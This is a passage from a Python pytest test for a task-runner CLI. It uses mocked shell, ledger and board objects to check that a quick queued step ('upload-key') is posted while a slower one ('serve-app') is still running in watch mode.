    monkeypatch.delenv("MANDATELY_LEDGER_URL", raising=False)
    pol = standing_rules(tmp_path)
    state = tmp_path / "state"
    state.mkdir()
    led = SQLiteLedger(state / "ledger.db")
    now = datetime.now(timezone.utc)
    for key, command in (("WX-7", "serve-app"), ("WX-8", "upload-key")):
        _opened(pol, led, key, command, at=now - timedelta(minutes=1))
        steps.ask_run(pol, led, key, "dev@wexby.example", "Dev", now)
    led.db.close()
    b = Board([a_step(ref="WX-7", command="serve-app"), a_step(ref="WX-8")])
    b.account = DEV
    release, seen = threading.Event(), []

    def shell(cmd, *_, **__):
        if cmd == "serve-app":
            release.wait(10)
        return 0, "key saved"
    monkeypatch.setattr(local, "load_connections", lambda rules: {"board": {}})
    monkeypatch.setattr(local, "connect", lambda conns, *a: (b, None))
    monkeypatch.setattr(person, "shell", shell)
    real_sleep = time.sleep

    def sleep(_s):
        deadline = time.monotonic() + 5
        while not b.posted and time.monotonic() < deadline:
            real_sleep(0.01)
        seen.append([ref for ref, _ in b.posted])                # after the first look, A still running
        release.set()
        raise KeyboardInterrupt
    on_the_watch_s_wait(monkeypatch, sleep)
    args = Namespace(state=str(state), unmerged=False, watch=True, auto=False, for_person=None, every="5s", name="lap")
    assert runner_cli._runner_steps(args, tmp_path, pol, tmp_path / ".mandately") == 0
    assert seen == [["WX-8"]] and sorted(ref for ref, _ in b.posted) == ["WX-7", "WX-8"]
